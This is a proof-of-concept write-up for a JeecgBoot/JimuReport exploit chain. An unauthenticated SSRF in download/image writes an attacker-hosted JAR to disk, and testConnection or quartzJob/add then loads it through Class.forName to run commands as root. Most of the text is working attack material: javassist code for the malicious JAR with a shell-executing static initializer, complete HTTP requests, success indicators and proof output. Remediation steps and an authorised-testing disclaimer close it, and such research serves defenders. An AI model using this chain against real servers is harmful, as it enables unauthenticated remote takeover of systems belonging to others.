# JeecgBoot / JimuReport `download/image` SSRF → `Class.forName` Remote Code Execution

> Environment: local vulhub `jeecg-boot:3.5.3` (jimureport 1.5.9), OpenJDK 8u342.
> `download/image` and `testConnection` are unauthenticated in this version, so the default chain
> requires **no credentials**; the `/sys/quartzJob/add` variant needs any logged-in account.

---

## 1. Overview

| # | Issue | Endpoint | Parameter | Auth |
|---|---|---|---|---|
| 1 | SSRF + arbitrary file write | `GET /jmreport/download/image` | `imageUrl` | none |
| 2 | Attacker-controlled class loading | `POST /jmreport/testConnection` | `dbDriver` | none |
| 3 | Attacker-controlled class loading (alt.) | `POST /sys/quartzJob/add` | `jobClassName` | any logged-in user |

Chain: the server first downloads an attacker-supplied JAR from an attacker URL and writes it to a
fixed directory; the written path is then passed as a `jar:file:` class name to `Class.forName`,
which loads and initializes the class → command execution.

Issue 2 and issue 3 are interchangeable triggers — either one resolves the written JAR, and both are
documented below. Issue 3 requires a valid `X-Access-Token` but performs **no role check**, and its
`Class.forName` is the single-argument form, so the static initializer runs as soon as `/add` is
submitted (no cron wait).

> `evil.jar` in this repository executes `id` in its static initializer and writes the result to
> `/tmp/pwned`, which is used as the RCE proof.

---

## 2. Building the Malicious JAR

The class internal name must equal `jar:file:<absolute path>!/P` (slash form); the static
initializer runs the payload:

```java
// Evil.java (javassist)
CtClass cc = p.makeClass("PayloadClass");
CtConstructor ci = cc.makeClassInitializer();
// static initializer: run "id" and write the output to /tmp/pwned
ci.setBody("{ try {"
         + "  java.lang.Process pr = java.lang.Runtime.getRuntime()"
         + "    .exec(new String[]{\"/bin/sh\",\"-c\",\"id\"});"
         + "  java.io.InputStream is = pr.getInputStream();"
         + "  byte[] buf = new byte[4096]; int n = is.read(buf);"
         + "  java.io.FileOutputStream fo = new java.io.FileOutputStream(\"/tmp/pwned\");"
         + "  if (n > 0) fo.write(buf, 0, n);"
         + "  fo.close(); is.close();"
         + "} catch (Throwable t) {} }");
cc.setName("jar:file:/opt/upFiles/designreport/images/pwn!/P");
// package as a JAR with entry P.class (the committed evil.jar is this artifact)
```

Notes:
- The internal name must be the slash form (the dotted form raises `ClassFormatError: Illegal class name`).
- Serve the JAR over any HTTP server reachable by the target (here: container-local `127.0.0.1:8088`).

---

## 3. Verification

### STEP 1 — SSRF fetch and write

```
GET /jeecg-boot/jmreport/download/image?imageUrl=http://127.0.0.1:8088/pwn HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:143.0) Gecko/20100101 Firefox/143.0
Accept: */*
Connection: close
```

Response:

```http
HTTP/1.1 200
Content-Type: application/json;charset=UTF-8

{"success":true,"message":"","code":0,"result":"/designreport/images/pwn","timestamp":1796372370956}
```

File on disk:

```
$ docker exec cve-2023-4450-jeecg-boot-system-1 ls -la /opt/upFiles/designreport/images/pwn
-rw-r--r-- 1 root root 699 Dec  4 08:19 /opt/upFiles/designreport/images/pwn
```

### STEP 2 — trigger `Class.forName`

```
POST /jeecg-boot/jmreport/testConnection HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:143.0) Gecko/20100101 Firefox/143.0
Content-Type: application/json
Content-Length: 155
Connection: close

{"dbType":"mysql","dbDriver":"jar:file:.opt.upFiles.designreport.images.pwn!.P","dbUrl":"jdbc:mysql://127.0.0.1:1/x?r=1","dbUsername":"a","dbPassword":"b"}
```

Response:

```http
HTTP/1.1 200
Content-Type: application/json;charset=UTF-8

{"success":false,"message":"数据库连接失败：Communications link failure\n\nThe last packet sent successfully to the server was 0 milliseconds ago. The driver has not received any packets from the server.","code":500,"result":null,"timestamp":1796372371320}
```

`Communications link failure` is the **success indicator**: `Class.forName` already loaded and
initialized the class, and execution continued to `DriverManager.getConnection` (failing to reach
MySQL is expected).

### RCE proof

```
$ docker exec cve-2023-4450-jeecg-boot-system-1 ls -la /tmp/pwned && cat /tmp/pwned
-rw-r--r-- 1 root root 39 Dec  4 08:19 /tmp/pwned
uid=0(root) gid=0(root) groups=0(root)
```

The `id` command ran as **root**; its output was written to `/tmp/pwned` — code execution confirmed.

### STEP 2 (alternative) — trigger via `/sys/quartzJob/add`

Same written JAR, different sink. Requires any valid `X-Access-Token`; the controller carries no
role annotation. `Class.forName` here is the single-argument form, so the static initializer fires
during `/add` itself.

```
POST /jeecg-boot/sys/quartzJob/add HTTP/1.1
Host: 127.0.0.1:8080
X-Access-Token: <any valid jeecg JWT>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:143.0) Gecko/20100101 Firefox/143.0
Content-Type: application/json;charset=UTF-8
Content-Length: 161
Connection: close

{"jobClassName":"jar:file:.opt.upFiles.designreport.images.pwq1796374482!.P","cronExpression":"0 0 0 * * ? *","parameter":"","description":"lab-test","status":0}
```

Response:

```http
HTTP/1.1 200
Content-Type: application/json

{"success":false,"message":"jar:file:.opt.upFiles.designreport.images.pwq1796374482!.P cannot be cast to org.quartz.Job","code":500,"result":null,"timestamp":1796374503083}
```

`cannot be cast to org.quartz.Job` is the **success indicator**: `Class.forName` already loaded and
initialized the class; the failure occurs on the following `(Job) class1.newInstance()` cast, i.e.
after the static initializer has run. The job is not persisted (the exception aborts
`saveAndScheduleJob`), so nothing has to be cleaned up.

```
$ docker exec cve-2023-4450-jeecg-boot-system-1 cat /tmp/pwned
uid=0(root) gid=0(root) groups=0(root)
```

Notes specific to this sink:
- The filename must stay extension-less (see STEP 1) — `x.jar` becomes `x/jar` after
  `Class.forName`'s `.` → `/` rewrite and the path no longer matches.
- To make the endpoint return `success:true`, the payload class would need to implement
  `org.quartz.Job` and provide `execute(JobExecutionContext)`; this is unnecessary for RCE.
- The committed `evil.jar` has internal name `jar:file:/opt/upFiles/designreport/images/pwn!/P`, so
  when reusing it verbatim, land it as `pwn` and send
  `"jobClassName":"jar:file:.opt.upFiles.designreport.images.pwn!.P"`.
- A JVM initializes a given class only once. If STEP 2 was already run against the same JAR path,
  the alternative trigger on the same JVM will not re-execute the static initializer — restart the
  application (or land a JAR with a different filename) between the two triggers.

---

## 4. Remediation

1. Add authentication to `/jmreport/download/image`; allow-list schemes/hosts for `imageUrl` and
   block internal ranges and metadata addresses.
2. Generate the on-disk filename server-side (do not derive it from the URL) and validate content type.
3. In `testConnection`, validate `dbDriver` against an allow-list of JDBC driver classes and reject
   any name containing `:` `!` `/`.
4. In `/sys/quartzJob/add`, validate `jobClassName` against a package allow-list (e.g. must start
   with `org.jeecg.`) and reject `:` `!` `/`; add a role check to the controller.
5. Replace the default `jeecg.signatureSecret`; do not treat the signature as authentication.

---

## 5. Disclaimer

Provided for defensive research and authorized testing only. Do not use against systems you do not
own or have explicit permission to test.
